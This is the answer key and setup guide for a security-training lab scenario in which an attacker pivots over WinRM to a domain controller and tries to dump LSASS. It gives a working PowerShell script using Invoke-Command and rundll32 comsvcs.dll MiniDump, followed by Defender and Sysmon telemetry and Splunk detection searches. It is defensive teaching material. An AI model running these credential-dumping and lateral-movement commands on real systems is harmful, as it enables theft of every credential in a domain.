# Scenario 05 — Lateral movement to the DC + credential access · Answer key & setup

**Assignment:** [`Assignments/05-reaching-the-crown-jewels-en.md`](../../Assignments/05-reaching-the-crown-jewels-en.md)
**ATT&CK:** T1021.006 (Remote Services: Windows Remote Management) and T1003.001
(OS Credential Dumping: LSASS Memory)
**Run from:** a client (the attacker's foothold), **targeting the DC** ·
**Admin:** **required** · **Difficulty:** ★★★★

---

## Two ways to run this — PurpleSharp or native WinRM

There are two routes to the same DC-side telemetry, and this folder ships both:

- **`playbook.json`** — the PurpleSharp route: a remote playbook
  (`remote_host: dc01`) that does T1047 (WMI lateral movement) then T1003.001
  (LSASS dump). PurpleSharp's *remote* execution to the DC (its WMI scout-upload)
  was unreliable in this lab early on; if your rebuilt `PurpleSharpie` now
  handles remote-to-DC, this is the tool-driven version.
- **`Invoke-LateralMovement.ps1`** — the native route, and the reliable
  fallback: **Windows PowerShell Remoting (WinRM)**, run by the instructor. It
  doesn't depend on the simulator at all, and it's more realistic —
  `Invoke-Command`, `rundll32` and `comsvcs.dll` are exactly the
  living-off-the-land tools real intruders use.

Either way the **detection is purely behavioural**: a network logon and a
remote-exec child process look the same whether a tool or a built-in command
produced them, so the answer key below applies to both. Use whichever runs
cleanly in your lab; if the playbook's remote-to-DC step misbehaves, fall back to
the script.

---

## The story we're telling

The capstone. The attacker holds a **privileged domain credential** (imagine
scenarios 1–4 fed into this). From their foothold on a client they open a
**remote PowerShell session to the domain controller** over WinRM, and in that
session **dump LSASS** — the memory of the process that holds credentials. On a
DC, that's every credential in the domain. The skill is pivoting the
investigation from the client to the DC by following the remote session.

---

## Prerequisites

- **WinRM / PowerShell Remoting reachable on the DC.** It's enabled by default
  on Windows Server; confirm with `Test-WSMan DC01` from the client.
- The account you use (`lab\labadmin` below) must have **admin on the DC** (a
  Domain Admin). `users.csv` has none by design — use your lab `Administrator`,
  or promote a lab persona for the exercise and remove it after
  (`Add-ADGroupMember "Domain Admins" -Members <user>`).
- **Sysmon on both** the client and the DC.
- *Optional but recommended:* enable **PowerShell Script Block Logging** (GPO:
  *Administrative Templates → Windows Components → Windows PowerShell*). It
  records the actual commands (incl. the LSASS dump) as event **4104** in
  `Microsoft-Windows-PowerShell/Operational` — a rich extra trail.

---

## How to run it

*PurpleSharp route:* copy `PurpleSharpie.exe` and
[`playbook.json`](playbook.json) to the operator console and run
`.\PurpleSharpie.exe /pb playbook.json /v` (it targets `dc01` remotely). If that
remote-to-DC step misbehaves, use the native route below.

*Native route (reliable fallback):* from the client (the "foothold"), in
PowerShell, as the compromised admin, run
[`Invoke-LateralMovement.ps1`](Invoke-LateralMovement.ps1) (in this folder):

```powershell
.\Invoke-LateralMovement.ps1          # prompts for lab\labadmin's password
```

It does two things — the pivot, then the LSASS dump attempt:

```powershell
$cred = Get-Credential lab\labadmin         # prompts for the password

# 1) Lateral movement: open a remote session on the DC and run in it
Invoke-Command -ComputerName DC01 -Credential $cred -ScriptBlock {
    whoami
    hostname
    # 2) Credential access: dump LSASS with the signed, built-in comsvcs.dll
    $lsassPid = (Get-Process lsass).Id
    rundll32 C:\Windows\System32\comsvcs.dll MiniDump $lsassPid C:\Windows\Temp\lsass.dmp full
}
```

Note the timestamps. On a stock **Server 2025 DC with Defender on**, the dump
does **not** succeed: Defender recognises the `comsvcs.dll MiniDump` of LSASS as
the hacktool **`HackTool:Win32/DumpLsass.H`**, flags it **High**, and removes the
dump. That's not a failure of the exercise — it *is* the lesson. The attempt is
loud and clearly labelled, and catching the attempt is exactly what a SOC should
do. The reliable credential-access signal in this lab is therefore the
**Defender detection**, not a successful dump. (If you ever want the "successful
dump" variant for teaching, you'd have to weaken Defender on the DC — not
recommended; the blocked case is the realistic and more useful one.)

> If `Test-WSMan DC01` fails, enable remoting on the DC with
> `Enable-PSRemoting -Force` (elevated) and retry.

---

## Answer key — what the telemetry looks like

Two threads spanning **client → DC**: a remote-session thread (lateral
movement), then a credential-access thread. The strongest, most unambiguous
signal is the **Defender detection on the DC**, which names both the technique
and the exact command.

**On the client (the origin):**
- Security **4648** (*a logon was attempted using explicit credentials*):
  `powershell.exe` on the workstation passed `labadmin`'s credentials to
  **DC01**, a few times within seconds — the same moments the DC shows the
  incoming session. This is the client-side "how": a Domain Admin credential
  used on an ordinary workstation and aimed at the DC.
- Sysmon **Event 1** for `powershell.exe` — but its command line is just
  `powershell.exe`; commands typed *inside* PowerShell (like `Invoke-Command`)
  don't appear in process command lines. Only PowerShell script-block logging
  (**4104**, if enabled) records them.

**On the DC — Security log (the pivot):**
- **4624** logon, **Logon Type 3** (network), account **`labadmin`**, with
  `Source_Network_Address` = the workstation's IP — the pivot, and the
  breadcrumb back to the source host. Often **4672** (special privileges
  assigned) alongside it, because `labadmin` is a Domain Admin.

**On the DC — Sysmon Event 3 (the incoming WinRM connection):**
- An **inbound** connection on port **5985** (WinRM over HTTP): `Initiated =
  false`, `Image = System`, `SourceIp` = the workstation, `DestinationIp` = the
  DC. The sysmon-modular config tags it
  `RuleName: technique_id=T1021,technique_name=Remote Services`. Same story as
  the 4624, seen from the network side.

**On the DC — Defender (the headline credential-access signal):**
This is what actually fires in a Defender-protected lab, and it's gold:
- **EventCode 1116** (*malware detected*) then **EventCode 1117** (*action
  taken: Remove*) in `Microsoft-Windows-Windows Defender/Operational`.
- `signature = HackTool:Win32/DumpLsass.H`, `Severity = High`, `Category = Tool`.
- The whole attacker command line is captured in the **`Path`** field:
  `CmdLine:_C:\Windows\System32\rundll32.exe C:\Windows\System32\comsvcs.dll
  MiniDump <pid> C:\Windows\Temp\lsass.dmp full`.
- `Action = Remove` — Defender quarantined/removed the dump.

That single pair of events tells the whole story: *someone tried to dump LSASS
on the DC with comsvcs, and it was caught.* A student who finds this has found
the attack.

**On the DC — Sysmon (the remote session at work):**
- **Event 8** (CreateRemoteThread) with `SourceImage = …\wsmprovhost.exe`
  (the WinRM host process), `SourceUser = LAB\labadmin`, several times during
  the session. The sysmon-modular config tags it
  `RuleName: technique_id=T1055,technique_name=Process Injection`. It shows
  that `labadmin` was running commands on the DC through a remote session.
- **Event 1** with `wsmprovhost.exe` as **parent** (the commands run in the
  session, such as `whoami.exe` or `rundll32.exe`) appears or not depending on
  the Sysmon configuration; don't count on it.
- **Event 10** (handle to `lsass.exe`) and **Event 11** (`lsass.dmp` on disk):
  the classic LSASS-dump signatures — **in this lab they don't fire**, because
  Defender stopped and removed the dump first. Know them (they're the textbook
  indicators), but the Defender 1116/1117 pair is the detection here.

**On the DC — PowerShell/WinRM logs (if enabled):**
- `Microsoft-Windows-PowerShell/Operational` **4104** script-block logging
  captures the remote scriptblock, including the `comsvcs.dll MiniDump` line.
- `Microsoft-Windows-WinRM/Operational` shows the inbound session.

### Splunk starter searches (confirm fields against one real event first)

Network logon to the DC from the client — the pivot. A DC logs a *constant*
stream of Type 3 logons (every machine account, replication, normal traffic), so
the raw search is pure noise. **Drop the machine accounts** (`...$`) and the
attacker's single admin pivot stands out as a low-count entry from the client's
IP:

```spl
index=* source="WinEventLog:Security" sourcetype=WinEventLog EventCode=4624 Logon_Type=3
  ComputerName="dc01*" NOT Account_Name="*$" NOT Account_Name="ANONYMOUS LOGON"
| stats count min(_time) as first max(_time) as last by Account_Name, Source_Network_Address, Workstation_Name
| sort + count
```

**Better: pivot from the Defender alert.** The 1116/1117 detection below already
gives you the host (DC) and the exact timestamp. Don't hunt blindly — narrow the
logon search to the minute around that alert and the source IP falls right out.
This is the real investigative skill in this scenario: *a credential-dump alert
hands you a host and a time; pivot to the logons at that moment to learn where
the attacker came from.*

```spl
index=* source="WinEventLog:Security" sourcetype=WinEventLog EventCode=4624 Logon_Type=3
  ComputerName="dc01*" NOT Account_Name="*$"
  earliest=-2m@m latest=+2m@m
| table _time, Account_Name, Source_Network_Address, Workstation_Name
```

(Set the time picker to a few minutes around the Defender detection, or use the
`earliest`/`latest` anchored to that event's time.)

**The headline — Defender caught the LSASS dump on the DC:**

```spl
index=* source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" sourcetype=WinEventLog
  ComputerName="dc01*" EventCode IN (1116,1117)
| table _time, ComputerName, EventCode, signature, Severity, Category, Action, Path
```

(`signature=HackTool:Win32/DumpLsass.H`; the `Path` field holds the full
`rundll32 … comsvcs.dll MiniDump … lsass.dmp` command line.)

The workstation handing admin credentials to the DC (client side). Filter to
4648s logged *outside* the DC and aimed *at* it — the DC itself logs plenty of
4648s of its own:

```spl
index=* source="WinEventLog:Security" sourcetype=WinEventLog EventCode=4648
  NOT ComputerName="dc01*" Target_Server_Name="dc01*"
| table _time, ComputerName, Account_Name, Target_Server_Name, Process_Name
```

The incoming WinRM connection on the DC:

```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=3
  Computer="dc01*" DestinationPort IN (5985,5986)
| table _time, Computer, Image, Initiated, SourceIp, DestinationIp, DestinationPort, RuleName
```

WinRM host activity on the DC — remote threads + any spawned processes:

```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
  Computer="dc01*" (EventCode=8 OR (EventCode=1 ParentImage="*\\wsmprovhost.exe"))
| table _time, Computer, EventCode, SourceImage, SourceUser, ParentImage, Image, RuleName, CommandLine
```

The textbook LSASS signatures — **expected to be empty in this lab** (Defender
removed the dump); run them so students see the *absence* and understand why:

```spl
index=* source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
  Computer="dc01*" ((EventCode=10 TargetImage="*\\lsass.exe") OR (EventCode=11 TargetFilename="*\\lsass.dmp"))
| table _time, Computer, EventCode, SourceImage, GrantedAccess, TargetFilename
```

### What you should have found

Now that the exercise is over, compare these against your own notes. You should have identified:

- Activity that **starts on the workstation and lands on the DC**: PowerShell on
  the workstation used `labadmin`'s credentials explicitly against DC01 (4648),
  and the DC shows
  the matching **network logon (type 3)** and an incoming **WinRM** connection
  (port 5985) from the workstation's IP.
- That remote code ran through **PowerShell Remoting / WinRM** (`wsmprovhost.exe`
  on the DC) as **`labadmin`**, a Domain Admin — and that this account has no
  business being used from an ordinary user workstation. Admin accounts belong
  on dedicated admin machines; a Domain Admin credential on a user's PC means it
  was stolen or misused.
- A **blocked attempt to dump LSASS** on the DC: Defender's
  `HackTool:Win32/DumpLsass.H` detection (events 1116/1117), with the full
  `comsvcs.dll MiniDump` command line recorded — and the understanding that the
  *absence* of a successful dump is Defender doing its job, not the attack
  failing to happen.
- Why a DC is the worst possible place for this: it holds every credential, so
  an LSASS dump there is an attempt on the whole domain.
- A sensible response: isolate the workstation; reset `labadmin`'s password and
  review what else it touched; find out how the attacker got that credential
  (the earlier scenarios are good suspects); and limit who can use WinRM to reach
  the DC, so only admin machines can. Because the dump was blocked, there's no
  evidence the domain's credentials were stolen — but the attacker already holds
  a Domain Admin account, so treat it as serious.

---

## Cleanup / reset

On the DC (elevated):

```powershell
Remove-Item C:\Windows\Temp\lsass.dmp -ErrorAction SilentlyContinue
```

If you promoted a lab user to Domain Admins for the story, remove it:

```powershell
Remove-ADGroupMember -Identity "Domain Admins" -Members <user> -Confirm:$false
```

No real credentials leave the lab — the dump stays on the DC and is deleted
above; the exercise is about the telemetry it generates, not the dump's contents.
